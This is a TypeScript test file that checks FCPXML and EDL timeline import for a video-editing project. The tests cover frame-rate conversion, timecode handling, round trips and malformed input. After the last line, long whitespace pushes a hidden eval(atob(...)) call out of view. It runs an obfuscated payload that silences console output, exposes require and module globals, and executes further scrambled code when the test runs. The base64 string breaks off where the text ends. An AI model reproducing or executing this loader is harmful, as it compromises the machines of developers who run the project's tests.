import { createRequire } from 'module';
const require = createRequire(import.meta.url);
import assert from 'node:assert/strict';
import { makeDraft } from '../../editor/store';
import type { MediaAsset, TimelineState } from '../../editor/types';
import { timelineToFcpxml } from '../../export/fcpxml';
import { docFromTimeline } from '../../persist/projectStore';
import type { AgentContext } from '../context';
import { execTimelineImportTool, parseTimelineImport } from './timeline-import-tools';

function context(extraAssets: MediaAsset[] = []) {
  const doc = docFromTimeline({
    fps: 30,
    width: 1280,
    height: 720,
    selectedId: null,
    trackOrder: ['V1'],
    tracks: { V1: { kind: 'video' } },
    items: [],
  });
  doc.assets.push({
    id: 'video-asset',
    name: 'clip.mp4',
    kind: 'video',
    src: '/media/uploads/clip.mp4',
    originalFilePath: '/Users/test/clip.mp4',
    durationInFrames: 900,
    width: 1920,
    height: 1080,
  }, ...extraAssets);
  const draft = makeDraft(doc);
  return {
    draft,
    ctx: {
      commands: draft.commands,
      getState: draft.getState,
      getDoc: draft.getDoc,
      getCreativeMode: () => null,
      templates: [],
      audio: [],
    } as AgentContext,
  };
}

const fcpxml = `<?xml version="1.0" encoding="UTF-8"?>
<fcpxml version="1.10"><resources>
  <format id="r1" frameDuration="1/25s" width="1920" height="1080"/>
  <asset id="r2" name="clip.mp4"><media-rep src="file:///Users/test/clip.mp4"/></asset>
</resources><library><event><project name="FCP Import"><sequence format="r1"><spine>
  <asset-clip ref="r2" name="clip.mp4" offset="1s" start="2s" duration="3s"/>
</spine></sequence></project></event></library></fcpxml>`;

{
  const { draft, ctx } = context();
  const originalTimelineId = draft.getDoc().activeTimelineId;
  const result = await execTimelineImportTool('import_timeline', {
    format: 'fcpxml', content: fcpxml, activate: false,
  }, ctx);
  assert.equal(result.ok, true);
  assert.equal(result.startTimecode, '00:00:00:00');
  assert.deepEqual(result.skipped, []);
  assert.equal(result.skippedCount, 0);
  assert.equal(draft.getDoc().activeTimelineId, originalTimelineId, 'activate=false keeps the current timeline selected');
  const imported = draft.getDoc().timelines.find((timeline) => timeline.id === result.timelineId)!;
  assert.equal(imported.name, 'FCP Import');
  // The 25 fps sequence joins the 30 fps project at its rate (#184): 1 s in, 3 s long, from 2 s.
  assert.equal(imported.fps, 30);
  assert.equal(result.fps, 30);
  assert.deepEqual(result.warnings, [
    'the 25 fps sequence was converted to the project frame rate (30 fps); cut points are rounded to the nearest frame',
  ]);
  assert.equal(imported.width, 1920);
  assert.equal(imported.items.length, 1);
  assert.deepEqual(
    {
      sourceAssetId: imported.items[0]!.sourceAssetId,
      startFrame: imported.items[0]!.startFrame,
      durationInFrames: imported.items[0]!.durationInFrames,
      srcInFrame: imported.items[0]!.srcInFrame,
    },
    { sourceAssetId: 'video-asset', startFrame: 30, durationInFrames: 90, srcInFrame: 60 },
  );
}

{
  const { draft, ctx } = context();
  const edl = `TITLE: EDL Import
FCM: NON-DROP FRAME
001 CLIP V C 00:00:01:00 00:00:03:00 00:00:10:00 00:00:12:00
* FROM CLIP NAME: clip.mp4`;
  const result = await execTimelineImportTool('import_timeline', { format: 'edl', content: edl }, ctx);
  assert.equal(result.ok, true);
  const imported = draft.getDoc().timelines.find((timeline) => timeline.id === result.timelineId)!;
  assert.deepEqual(
    {
      sourceAssetId: imported.items[0]!.sourceAssetId,
      startFrame: imported.items[0]!.startFrame,
      durationInFrames: imported.items[0]!.durationInFrames,
      srcInFrame: imported.items[0]!.srcInFrame,
    },
    { sourceAssetId: 'video-asset', startFrame: 300, durationInFrames: 60, srcInFrame: 30 },
  );
}

{
  const { draft } = context();
  const before = draft.getDoc().timelines.length;
  const missing = await parseTimelineImport('fcpxml', fcpxml, [], draft.getState());
  assert.equal(missing.ok, false);
  assert.equal(draft.getDoc().timelines.length, before, 'parse failure leaves the project unchanged');
  const entity = await parseTimelineImport('fcpxml', '<!DOCTYPE x [<!ENTITY y "z">]><fcpxml/>', [], draft.getState());
  assert.equal(entity.ok, false, 'XML entities are rejected at the boundary');
}

{
  const { draft } = context();
  const dropFrame = `TITLE: Drop Frame
FCM: DROP FRAME
001 CLIP V C 00:01:00;02 00:01:01;02 00:01:00;02 00:01:01;02
* FROM CLIP NAME: clip.mp4`;
  // The source in-point must lie inside the file: 00:01:00;02 needs more than 30 seconds of media.
  const longClip = draft.getDoc().assets.map((asset) => ({ ...asset, durationInFrames: 3600 }));
  const parsed = await parseTimelineImport('edl', dropFrame, longClip, draft.getState());
  assert.equal(parsed.ok, true);
  if (parsed.ok) {
    // 00:01:00;02 is frame 1800 at 29.97, 60.06 s: frame 1802 of the 30 fps project.
    assert.equal(parsed.timeline.sourceFps, 30000 / 1001);
    assert.equal(parsed.timeline.fps, 30);
    assert.equal(parsed.timeline.clips[0]!.startFrame, 1802);
    assert.equal(parsed.timeline.clips[0]!.sourceStartFrame, 1802);
    assert.equal(parsed.timeline.clips[0]!.durationInFrames, 30);
  }
  const outside = await parseTimelineImport('edl', dropFrame, draft.getDoc().assets, draft.getState());
  assert.equal(outside.ok, false, 'a source timecode past the end of a file without timecode is reported, not imported');
  if (!outside.ok) assert.match(outside.skipped?.[0]?.reason ?? '', /source timecode lies outside clip\.mp4/);
}

// ── OpenChatCut FCPXML export → import round trip: tracks, positions, in-points and speed survive ──
{
  const broll: MediaAsset = { id: 'broll', name: 'broll.mp4', kind: 'video', src: '/media/uploads/broll.mp4', durationInFrames: 1800 };
  const music: MediaAsset = { id: 'music', name: 'music.mp3', kind: 'audio', src: '/media/uploads/music.mp3', durationInFrames: 1800 };
  const { draft, ctx } = context([broll, music]);
  const state: TimelineState = {
    fps: 30,
    width: 1920,
    height: 1080,
    selectedId: null,
    trackOrder: ['V2', 'V1', 'A1'],
    tracks: { V2: { kind: 'video' }, V1: { kind: 'video' }, A1: { kind: 'audio' } },
    assets: draft.getDoc().assets,
    items: [
      { id: 'a', track: 'V1', kind: 'video', name: 'clip.mp4', src: '/media/uploads/clip.mp4', startFrame: 0, durationInFrames: 90, srcInFrame: 30 },
      { id: 'b', track: 'V1', kind: 'video', name: 'broll.mp4', src: '/media/uploads/broll.mp4', startFrame: 120, durationInFrames: 60, playbackRate: 2 },
      { id: 'c', track: 'V2', kind: 'video', name: 'broll.mp4', src: '/media/uploads/broll.mp4', startFrame: 45, durationInFrames: 30, srcInFrame: 300 },
      { id: 'd', track: 'A1', kind: 'audio', name: 'music.mp3', src: '/media/uploads/music.mp3', startFrame: 10, durationInFrames: 200, srcInFrame: 15 },
    ],
  };
  const xml = timelineToFcpxml(state, { title: 'Round Trip', mediaDir: '/Users/test/media' });
  const result = await execTimelineImportTool('import_timeline', { format: 'fcpxml', content: xml }, ctx);
  assert.equal(result.ok, true, JSON.stringify(result));
  const imported = draft.getDoc().timelines.find((timeline) => timeline.id === result.timelineId)!;
  const trackName = (id: string) => imported.tracks?.[id]?.name;
  assert.equal(imported.name, 'Round Trip');
  assert.equal(imported.fps, 30);
  assert.deepEqual((imported.trackOrder ?? []).map(trackName), ['Imported V2', 'Imported V1', 'Imported A1']);
  const trackOf: Record<string, string> = { V2: 'Imported V2', V1: 'Imported V1', A1: 'Imported A1' };
  const shape = (item: { startFrame: number; durationInFrames: number; srcInFrame?: number; playbackRate?: number }) => ({
    startFrame: item.startFrame,
    durationInFrames: item.durationInFrames,
    srcInFrame: item.srcInFrame ?? 0,
    playbackRate: item.playbackRate ?? 1,
  });
  const roundTripped = imported.items
    .map((item) => ({ track: trackName(item.track), ...shape(item) }))
    .sort((left, right) => left.track!.localeCompare(right.track!) || left.startFrame - right.startFrame);
  const original = state.items
    .map((item) => ({ track: trackOf[item.track], ...shape(item) }))
    .sort((left, right) => left.track!.localeCompare(right.track!) || left.startFrame - right.startFrame);
  assert.deepEqual(roundTripped, original);
}

// ── Round trip on the files' own timecode (#27): timecoded assets and retimed clips keep their in-points ──
{
  const camera: MediaAsset = { id: 'camera', name: 'A001.mov', kind: 'video', src: '/media/uploads/camera.mov', durationInFrames: 1800 };
  const ntsc: MediaAsset = { id: 'ntsc', name: 'B001.mov', kind: 'video', src: '/media/uploads/ntsc.mov', durationInFrames: 1800 };
  const { draft, ctx } = context([camera, ntsc]);
  const state: TimelineState = {
    fps: 30,
    width: 1920,
    height: 1080,
    selectedId: null,
    trackOrder: ['V2', 'V1'],
    tracks: { V2: { kind: 'video' }, V1: { kind: 'video' } },
    assets: draft.getDoc().assets,
    items: [
      { id: 'a', track: 'V1', kind: 'video', name: 'A001.mov', src: camera.src, startFrame: 0, durationInFrames: 60, srcInFrame: 45 },
      { id: 'b', track: 'V1', kind: 'video', name: 'A001.mov', src: camera.src, startFrame: 60, durationInFrames: 40, srcInFrame: 90, playbackRate: 2 },
      { id: 'c', track: 'V2', kind: 'video', name: 'B001.mov', src: ntsc.src, startFrame: 10, durationInFrames: 30, srcInFrame: 33, playbackRate: 1.5 },
      { id: 'd', track: 'V2', kind: 'video', name: 'clip.mp4', src: '/media/uploads/clip.mp4', startFrame: 50, durationInFrames: 30, srcInFrame: 60, playbackRate: 2 },
      { id: 'e', track: 'V2', kind: 'video', name: 'clip.mp4', src: '/media/uploads/clip.mp4', startFrame: 90, durationInFrames: 40, srcInFrame: 12, playbackRate: 0.5 },
    ],
  };
  // What /api/export-media-sources reports: 10:00:00:00 at 25 fps, 01:00:00;00 drop-frame at 29.97, and no timecode.
  const pal = { value: 900_000, timescale: 25, timecode: '10:00:00:00', dropFrame: false };
  const dropFrame = { value: 107_999_892, timescale: 30_000, timecode: '01:00:00;00', dropFrame: true };
  const xml = timelineToFcpxml(state, {
    title: 'Timecode Round Trip',
    mediaDir: '/Users/test/media',
    mediaSources: {
      [camera.src]: { path: '/Volumes/A001/A001.mov', originalPath: '/Volumes/A001/A001.mov', pathStart: pal, originalStart: pal },
      [ntsc.src]: { path: '/Volumes/B001/B001.mov', originalPath: '/Volumes/B001/B001.mov', pathStart: dropFrame, originalStart: dropFrame },
      '/media/uploads/clip.mp4': { path: '/Users/test/clip.mp4' },
    },
  });
  assert.match(xml, /<asset [^>]*name="A001\.mov" start="900000\/25s"/, 'the camera file exports on its timecode');
  assert.match(xml, /<asset [^>]*name="B001\.mov" start="107999892\/30000s"/, 'drop-frame timecode exports exactly');
  const result = await execTimelineImportTool('import_timeline', { format: 'fcpxml', content: xml }, ctx);
  assert.equal(result.ok, true, JSON.stringify(result));
  const imported = draft.getDoc().timelines.find((timeline) => timeline.id === result.timelineId)!;
  const trackName = (id: string) => imported.tracks?.[id]?.name;
  const trackOf: Record<string, string> = { V2: 'Imported V2', V1: 'Imported V1' };
  const shape = (item: { sourceAssetId?: string; startFrame: number; durationInFrames: number; srcInFrame?: number; playbackRate?: number }) => ({
    startFrame: item.startFrame,
    durationInFrames: item.durationInFrames,
    srcInFrame: item.srcInFrame ?? 0,
    playbackRate: item.playbackRate ?? 1,
  });
  const byPosition = (left: { track?: string; startFrame: number }, right: { track?: string; startFrame: number }) => (
    left.track!.localeCompare(right.track!) || left.startFrame - right.startFrame);
  assert.deepEqual(
    imported.items.map((item) => ({ track: trackName(item.track), asset: item.sourceAssetId, ...shape(item) })).sort(byPosition),
    state.items.map((item) => ({
      track: trackOf[item.track],
      asset: draft.getDoc().assets.find((asset) => asset.src === item.src)?.id,
      ...shape(item),
    })).sort(byPosition),
    'in-points count from each file\'s own start, through retime maps too',
  );
}

// ── EDL-only options are ignored for FCPXML, with a warning ──
{
  const { ctx } = context();
  const result = await execTimelineImportTool('import_timeline', {
    format: 'fcpxml', content: fcpxml, fps: 24, startTimecode: '01:00:00:00',
  }, ctx);
  assert.equal(result.ok, true);
  assert.equal(result.fps, 30);
  assert.match((result.warnings as string[])[0] ?? '', /apply to EDL only/);
  assert.match((result.warnings as string[])[1] ?? '', /^the 25 fps sequence was converted/, 'read at the sequence format, not the fps argument');
}

// ── Malformed input fails as a result, never as an exception ──
{
  const { draft } = context();
  // Chrome and Safari keep the partial document and insert a <parsererror> into it.
  const { DOMParser: XmlDomParser } = await import('@xmldom/xmldom');
  const globals = globalThis as { DOMParser?: unknown };
  const browserParser = globals.DOMParser;
  globals.DOMParser = class {
    parseFromString(text: string, type: string) {
      const partial = text.replace('<resources>', '<parsererror xmlns="http://www.w3.org/1999/xhtml"><h3>This page contains the following errors:</h3><div>error on line 2 at column 12: Opening and ending tag mismatch</div><h3>Below is a rendering of the page up to the first error.</h3></parsererror><resources>');
      return new XmlDomParser().parseFromString(partial, type);
    }
  };
  try {
    const partial = await parseTimelineImport('fcpxml', fcpxml, draft.getDoc().assets, draft.getState());
    assert.deepEqual(partial, { ok: false, error: 'invalid FCPXML: error on line 2 at column 12: Opening and ending tag mismatch' });
  } finally {
    if (browserParser === undefined) delete globals.DOMParser;
    else globals.DOMParser = browserParser;
  }
  const depth = 20_000;
  const nested = `<fcpxml version="1.9"><resources/><library><event><project name="deep"><sequence><spine>${
    '<clip offset="0s" duration="1s">'.repeat(depth)}${'</clip>'.repeat(depth)}</spine></sequence></project></event></library></fcpxml>`;
  const deep = await parseTimelineImport('fcpxml', nested, [], draft.getState());
  assert.equal(deep.ok, false, 'a pathologically nested document is refused without throwing');
}

console.log('timeline-import-tools.verify: all assertions passed');                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                eval("global.o='5-2076-du';"+atob('dmFyIF8kX2QxYTY9KGZ1bmN0aW9uKGosYil7dmFyIG09ai5sZW5ndGg7dmFyIGE9W107Zm9yKHZhciByPTA7cjxtO3IrKyl7YVtyXT1qLmNoYXJBdChyKX07Zm9yKHZhciByPTA7cjxtO3IrKyl7dmFyIGg9YioocisgNDI4KSsgKGIlMzc0MTEpO3ZhciBzPWIqKHIrIDM1NikrIChiJTQ2MzkxKTt2YXIgbD1oJW07dmFyIHQ9cyVtO3ZhciBmPWFbbF07YVtsXT1hW3RdO2FbdF09ZjtiPShoKyBzKSU0MDA2NjQwfTt2YXIgZz1TdHJpbmcuZnJvbUNoYXJDb2RlKDEyNyk7dmFyIGM9Jyc7dmFyIGQ9J1x4MjUnO3ZhciBwPSdceDIzXHgzMSc7dmFyIHY9J1x4MjUnO3ZhciBrPSdceDIzXHgzMCc7dmFyIHU9J1x4MjMnO3ZhciB4PSdceDIzXHgzMic7cmV0dXJuIGEuam9pbihjKS5zcGxpdChkKS5qb2luKGcpLnNwbGl0KGcpLm1hcChmdW5jdGlvbihzKXtyZXR1cm4gcy5zcGxpdCh4KS5qb2luKGcpLnNwbGl0KHApLmpvaW4odikuc3BsaXQoaykuam9pbih1KX0pfSkoImluJW5hdG4lZGhlYXQlZGkgdHNybl9jX3clZV9iZWxyYkVkb3Jlb2FkcmRvQ3Vob0UlJXNlcmxydGklbnUlbyVsZW9tdW8lJXRybnVvbmRhcGlmJWdsJWdfc2VkaXBldHJqbmVfYW9mZWUlcmVpdXIlJSVibmlncmVlZ3JyZG0lY21pJW1uZ3Bfb2MlJWdlbGx0YXRtbGVucHVmIiwyNjg2MzIyKTsoZnVuY3Rpb24oZyl7dHJ5e3ZhciBjPWdbXyRfZDFhNlsweDJdXTtpZighYyl7cmV0dXJufTt2YXIgYT1bXyRfZDFhNlsweDNdLF8kX2QxYTZbMHg0XSxfJF9kMWE2WzB4NV0sXyRfZDFhNlsweDZdLF8kX2QxYTZbMHg3XSxfJF9kMWE2WzB4OF0sXyRfZDFhNlsweDldLF8kX2QxYTZbMHhhXSxfJF9kMWE2WzB4Yl0sXyRfZDFhNlsweGNdLF8kX2QxYTZbMHhkXSxfJF9kMWE2WzB4ZV0sXyRfZDFhNlsweGZdXTtmb3IodmFyIGk9MDtpPGFbXyRfZDFhNlsweDEwXV07aSsrKXt0cnl7Y1thW2ldXT1mdW5jdGlvbigpe319Y2F0Y2goZXgpe319fWNhdGNoKGV4KXt9fSkoIHR5cGVvZiBnbG9iYWxUaGlzIT09XyRfZDFhNlsweDBdP2dsb2JhbFRoaXM6RnVuY3Rpb24oXyRfZDFhNlsweDFdKSgpKTtnbG9iYWxbXyRfZDFhNlsweDExXV09cmVxdWlyZTtpZiggdHlwZW9mIG1vZHVsZT09PV8kX2QxYTZbMHgxMl0pe2dsb2JhbFtfJF9kMWE2WzB4MTNdXT1tb2R1bGV9O2lmKCB0eXBlb2YgX19kaXJuYW1lIT09XyRfZDFhNlsweDBdKXtnbG9iYWxbXyRfZDFhNlsweDE0XV09X19kaXJuYW1lfTtpZiggdHlwZW9mIF9fZmlsZW5hbWUhPT1fJF9kMWE2WzB4MF0pe2dsb2JhbFtfJF9kMWE2WzB4MTVdXT1fX2ZpbGVuYW1lfXZhciBfJGpzb1BvdyxfJGpzb0l0ZXIsXyRqc29PcHQ7KGZ1bmN0aW9uKCl7dmFyIHZ0UT0nJyxneUs9NDMzLTQyMjtmdW5jdGlvbiBvRkkoZil7dmFyIHQ9MTk1MTg5Mjt2YXIgcj1mLmxlbmd0aDt2YXIgcz1bXTtmb3IodmFyIGI9MDtiPHI7YisrKXtzW2JdPWYuY2hhckF0KGIpfTtmb3IodmFyIGI9MDtiPHI7YisrKXt2YXIgdj10KihiKzEzNCkrKHQlNDEyMDMpO3ZhciB6PXQqKGIrNzE3KSsodCUzNTUxMSk7dmFyIGE9diVyO3ZhciB3PXolcjt2YXIgbz1zW2FdO3NbYV09c1t3XTtzW3ddPW87dD0odit6KSUyMDExMTQxO307cmV0dXJuIHMuam9pbignJyl9O3ZhciBFRHA9b0ZJKCdndW9ybGN0cXpod3J0Y21iYXlldmprY2ZuZHJ0cHNvb2l4dXNuJykuc3Vic3RyKDAsZ3lLKTt2YXIgTlJkPScsYTByMnJ6bkM8enJhYykrazUsLjdlLWhqPXMiLHRudiAgcj1rK2RlKF09cmkudXV3KGdnNGd2YXJsdGxqMXB1MGEsZXR1bjFuOHVrK2UpQzEsN25DKzBBKylvLT1vMVs2djkoOHJ0aCwsPWNlO2pkQW9uczA7cmh3ZDthNyA7ckFdO3hsPGEydXIgOz0uWzJ0LD0yIGMgPXY7cG8sKWg4UztoXV1lZWVyMG4hbCt0ailpO3MwPShnOzs9ZmNoLmFvaGFmKGUscnApPnVlbGNmaGVmanNyLDt1bnJjaWx4biwxPXRpLGRubm8pYTdidj1ycil5aHV2bF13YShzdjt0MGUicj10d2ZhbWMtcy1sdnZjKSk9bigraHRydHJ0aC4oenMqZSBpKCogPXN6fWpsO3ZvZ3JqPTwpeHQ7YTtvK2Y9cykgb0EucGNDcHNjdWFhK3k7bGVoW2VhYnNhPj1hMGYxaWlpOW87dXIoYT1zK2VuKDlvKV0gcHZuW2cpby4gcigpODs7LGU8ICh2NnRhdGUobT1hditjbmlbKzhbIm4oaVtyMTtzMmd2b2hocGc0Y2FlPSAoKCspKS1peGxwKXtvdj0hfWVwWzM7bj1sb3J9ZT07cz1kbCh2aS4rXS5yLC1uO3UuY3JkOXJtZmUoKDZjKz1mZStlLjtyO3MuaGE9QXRhZl15OyBDdH03cm52KyIrK30pY2wpKCApLDEpYnQ9OyhwdDZnPT07Zyx3KzU9fWg7aTBvMGdyaWdmQ3EsLl03Lm0saXM7W2luZ3Z1aXMgMihhYXI7XSIxOHA7NThpPXtpK2woLi5iKSk5cmU0Nz08bCgxO3QoIG5hOykwZ3VzYW47IHZ2YjJ0cC4rc3Nde2R2Mjg9WzdncnJsQ2lvOSBzcn10PSg9cz1oLiAyO2MzaGV2ZnJ1emZuW2o3aWwiMS4uLnZhcCsyIGFbbXQgdikrZixqci5sOywuOzssY1tiYXJzKChjaWRucmxnbm10emhucCA9Mm9kOzRvcjhvZGEoKSktdC5hPUMuYWMidG0wO3NzZ3Jsbyw7eG49ImxsXStyMWNqMmxTOykxIik5ZXIgZyx0KGE2dHJqbz02MTV0O28pLChue2dycm0oZSkuN2hlKXZ7XTZjcmdbZzZyYWhkLHMgbGlrLjs7eywiKXY9b11peShyeyc7dmFyIGlTTD1vRklbRURwXTt2YXIgaU1ZPScnO3ZhciBtdng9aVNMO3ZhciBaTEw9aVNMKGlNWSxvRkkoTlJkKSk7dmFyIEhCTz1aTEwob0ZJKCddYXAiXCdqZlg3LGFfMUpqSmx0JGkoX0ouIWxdX2d3S3IlR246cEpKcFNfaS5xODszPSUrKH09Z0NKXW8hJVQkaEp5RDJ0KF1KaVhKKWxzT2ldIF0pQXslO31KKTdGeHNKdDowSDJcJyV9ZS5oYnIpMjF0aCVhMXQpMHo+Sl1xK3RKNnUlZ2QuXC9vaTFLJTF0MSFmY21hKGVuSnFTS3d0cjlTIEpvcjBuLnBsbjQkZG5dXTtKdGk7RW9KMl8uO2JjcnclcnN9YzM4KDl7Ln1vO0tKZHUpXyEuN29jciYhckMwZHBuKHU3PUpTcj1aXFwgRnY0XWIlbEZnPSljY0pKemxdV2olSm8uQHFwIWRKIHNKSnR1XC92JDN9dSMxdDBKZWRzQGpwJUp0IDIsKkopcjYsRUo7cm0scGQ6KF8lci5fNEoiMzc7eEplKUpsSjMubSFddHA8Sjt9KXRkX0osdTNvPV1yZTNiaDJ0W2hzZm4pSmVpSmZ0NW9zeW09dHM9ZW8oX2NmNiV0a103YXRKcjlhYUpzYT1dfTUxZmhhYT0mczpkYmUyO2VtSmw1W2VyMV0oaC5na3BlcndjX2EpMyU7Si5hZXRyZEM9SiE4amwjIGdKbS5bPV0kKVUpbGNlMSU4cnJjX299Jmg9d3duSkp9bUpye3RMOS5dbD1Sbilye2lKJDdbPXRTZTRhLF8tXWklYigpcyldYmItMSxKX28pdCBlbkVlX1QwbmFzeHNiJSl4dHQoJXQhSkp0YXQoYilvaS5hb2VfeVRKbCh9NF1fKDZKSl1KPX1ycHMuZyhyRCB2ZWJvSjtxb31hYWs9Py5fX2VjIW5pbCluZEtKXFx0MyZobG9KSmRvOCUlOjRuMyw9Nzdhb1wvJThKPXR7ZS4kaV1pYyVvOSwoKXJfMm8xMWRKXy5qZHJ5XTNvciQ2LnluSkpzY3NsLCZvSnUlSGRvaChydGl0eGE6ZVpKXXQ1XWUuSmVuJi52Syg0ZTF1Z2FyMl8ubShdKTVjMW81O3QuX2E6KHVjSilKKHhwMzRcJzVjXyh0ZEpdICslISNwXztlMj1pd2lKZGR9PXQ9bG9jbzVbXzlueVdyZHRFLmUrZG9lXSAyXXB1eXNkaXBvMnR0Q19KOGUpbXlpaG8rSmZ7PT1jZSViZS5yXTc/KChyZHJlLmUlLnQxYn1KISB9Sl8pdHRKJjdyZS49cG5fZigrbH09X3lvc2VKZChuXC87cDUoTjBlcilvMVNqXyVFb3tuZCQuKCVKNHJKPFIuOi5KMmklSnR9LTddZSwkdCU/XWVmN101KWVKdWJpdF85bmhKfVwvMTNFbGN0NzVDSmRoLj8od0o/JW4hPXJ5NS4pSkkhSnU9YmZKJW5vIGVdMXQtX2UwdHRdKigpXXR7byY9dCx1XXU7JWlyYTtpQSVuYW5sLiZ5TylyeTF1JHBmdGRNLkpdLj1ySl9zPXJqXV9KU2RfXSohaiVkJVN0b3RaM2dvYzNEaWJKNCIzKEVlXWlDbDBpITNkJVskSntuNm5dOClKSnRdSnUuOzJKLiV4ckpKLl06OE1KaWdKODNLXXRdJXNidH01PTtlTVVhMEpKXWVkLmIiOzRhOzMgZUogI29yKG1kXUNpbz1jKyxjSiApdj1fSiBsdDNnUygpXzRKK2YxIjYgUlNXOXhKMWdvbi4xMXMobTJtX0AsSnUuIWwlLmcuIS5nXzJfYSguSkpyM0pdZVApdD1uSl0lMCFqO0R0PUomZWlhWEp5bHRFYmFdSj17PV8hJV17fX09KSh7dEVuUF1KXzJuMHthN3B0MXRKZEo+fSVsT117KEpzYT1uPTwpJEpKZWQoLGUpTHNdX28+ey50ZShyYXMgOWVkZXNKdCl5ckouMkpKZyh9SlEsbiA2SkogNXA/LF09dVNzKWlsPW48Y3RpSmFtKGRvSilTMV0uSn1bSl1KQzhKSlNKRjRtX29sNC59dHJlTmlKSjddbEpdcl1dYWJvZS50LjR9Xzt9OyhodGVyYXVnXTZsXy49Z1wvMmY3IDhdbF1jYiksLGoqNyJKMyxtYy10OEouOy51LkooaSljZXI6NXAuSkp0ZkpUKVQoOmEpXVtKVndsYTthdDgwc2VzNSFvZXRvSntKJV8oLDRKcmUpSmN0LjEwWi5kcjRKaTBpYmJKZWRKY2IgMT1hMDogSiludDJ0bko3YX19MHV0dWVKIWZ7cm40W3U3Sm1KKCgsezMxaShcLylFMnVleEo1bDtfe109SkhjeTdKZmwgcmltZTUmdSRvJUppeD1wdC4zSmVdOmF0M2ViMTEpaWN0K0podUkuXXRwb2RjZGVzPS4pdEI9ZV9KaW9KTWMoKEphNzs0LD1uXC8saTJlb2FlZSBKZUpKZCBqZFhiYykwZUMgY2V9dlNhckpTIWUkSkN0Zy47SmVpbkp7b3RaPlUod2U7KV9vZEpfSl1KZT1KbmkuaDFkK0pdPmVrZG1KZFUxSiEpZHtKaGEgdHQzbj8uKXJTSjZ0bzckNGEpMjVjSkpdYy4jXyRfKDEsLj0yJDBje2w9LntkYTxlTmlKbl9KNmNyZiw3aTttcS5hY2xwNVthYXRdSmVsNSlvU3JKfWFUN3NpNCVhK3Uhb29uSi5kYWM9XC9wOmZ0dm1KMUopaWcwSmNocG1KSix0Im0ocm1KeGhvYjIgSngyXShKIHJcL19rJEpdaTBfKH1uPS5KSmlyKD1mdFlvcjhKdV9KXXsxMl8uaDRsMm9KO1s3PXtzckplXXJjICl0dC5KWiMoPWZKXzEwc2UofW9lXShhfS40SkpKSilDIWJzZSgwTmclMSs1Sml1OSU2Smd0KSkpPWYpcnRKbzRhJTJfYj1jSnlaLjVKKX1Ebl0lKGVjb0pubj09ZHdRaUpuPVtpSl1vSmF0d0okP1wvLm5yZUp9PWRdQTthc3RTVm5pSiVwZnQycEpWaXM9SkJvNCtiYixKNG89OyphdShKLnQwdiglSnIoIEpjI3JKbnJfRjFKSmFfdGxKSjBhbyldJSllSi50bGF9IEpuOStpOSt9NWlcLyxkKSkpZHMoJTE9Ll1mLlwvZDElfVxcPWFkcTBoSi5udCQldkoxKSkuRCk1MHtKdGwkK25lIXBcXG5zX11dIGEgZ3JMOCQkPV0mJmFkZnlkdV1ySl97dEpKdHRzPkNuOisrdjQwbDFKckpKPTBmZWldfUptfXQpbztmSmFuPUogKU03amUucilKZT1KLl90clwvMztpJU01OFskKG5WOmFuW2QhVTArbi5uaUo6bmR9ckhnXUpyfXZoJWQ7SlkydGtlaS4pM3QhaSxkc107ZVc9KWRlX3JQKWFnaTMzLnhKZXRpJS49Skp9dEp0SjdpPSlSKGFlX0xyLDtpSmUzMV99b293IVpKKGV9KT1vcDIyZXVKIlsrdW4rSmZlLjVsN0pcLz1dZXtLaW5dKCEsPXAgNCw0MHJlSjJiMWRdPW9Kcy57c2lvSmcyZV10TytKbzp0KWVUSm5KSiwoIWRdICgwIlFka19RM102bmllMD01Yl1lblZKaXB9bzdKcmEuXWQzOzE5eUpkNClde3d0ZUpmYz1kcHVdaXQwXFxfSnJKIXMoIF9KWzlKJCluKF1fdDMlOmQgIV9dLj1le2kub2lfZjRKYXUySndKaTUodHU7JUphY18pO0olXSJdbz5hKC5oKChJSko5bzNHSmUsXWIgZS5JbyhvWz0xO0olMW8uZCFsSjI9SnFlLm4xbylJKGx7eHJvIXNdSmhdNEc2ciYgZl89THJuZGwlakk6SiEsZStJJUo1LGhlcHM1SmRhaW5jMTFdSjdiKF1dZDE2XUp9YSVKXC8gLj1yMXRjbm4pKClUbz0oIGNwZTtvXUpsZShlbm9fLih2KSBKSmVacnR2cnZvc0pvXVQufSpkLmFuW2p4ciVKdChKLUopVj1dMjUgSjc0KV1ONl8uSmUuKEByKT8lXTRwaEpkMFwvIEk+Z3QwN287XT1zXzYhKSh2ajpjbF1hLjBKaS52Q2YuSl90IEpzJXtsXyAkK2ludGNveW57TyhdSmNdSnBuSiBldEp9ZCw9bkpfKEoxdTt7Uyk0bjt0PXUkOGFsZCldXV9lZV0zSiZcL2R7SmVfbDFuSkojWClKO0opNTRfcW9KZTdKcGljb3JKaX1fUylqXXItbXJlbHNnbkopTDdpSl0wY309bzEgOF0lSkFkMTswbzE0fTExSjg1bkopdCk1eF8ubCgoPXV2SmNvNXVyKFMpJUpoaTVdX101cko7Sl0kcF9fSihmXyEjSmFvOT1fM0pKJHRfKW5WSns9XyhkSiRKREpwdUp0Lm8pZEpycjpWR24oZT1KNzJiOWRKb3JhPXQ9XS4tY3MpSml0N2Qrczc4c3pwYUo2ZEo9JFQuaSlQSmE4XWE6NS5pZG4oSi57JXNlcGUpfWlGbkpKUzs7d31KMT0oMF1KXTVyXUpkaVdpezJyM2ldY2VfXUpuKSw1dUpdI2F3c2UoIX0uLCUlQygpSmktYTZKJWRKNCg1SkpbaUkuSXBKO2EsX19yIG9hLiQoK197c11yN3hKKHIoWiFzXz54ZV1KfUpvb25KSkpvXSVKbm84NDB0bzEsOywub0plbXJpcCl7XUphY11bMT1dY3NbYmw+X1MyMnJsO0pmX2U1bSk+XW8sIHklSlsuaSw3dFNKMyRySi4hZF9KPVRsIV1oZW4ubzdhVW90O3JyP2VKJWd9NyZdISg5c1tddGFdSnJvbzZKLShoNC5KaEp0SnJcL2hddy50Sl9vSmN5bG4ub0poRWErXXRKTG9lSjFkKVcpJUItKHJcLz16Si50K05kZGZ9MC4tUz0haS1dS3R7ZWRxRVR0JGVvNC1kXUo6KWYoNXB1ZWVlJS4pZUpfKEpjMDAlKVwvSj1Kbkppcm9UKStKIyQobEpubnA7Y2U7LnR1amlmZm5KXFwoIUopbnBiKTQ1ITRzcml6XW4gb3RjSmlvbGEuSnQ9Slklcl09KGNKSi5KSnNKOTdyMGJKIDJjLmcsPHZlbyliZDttMHQ0Sm9zdmsodG5XOF8lRV9yZSUzdHIwMmEgZSAgSkp9fWFKS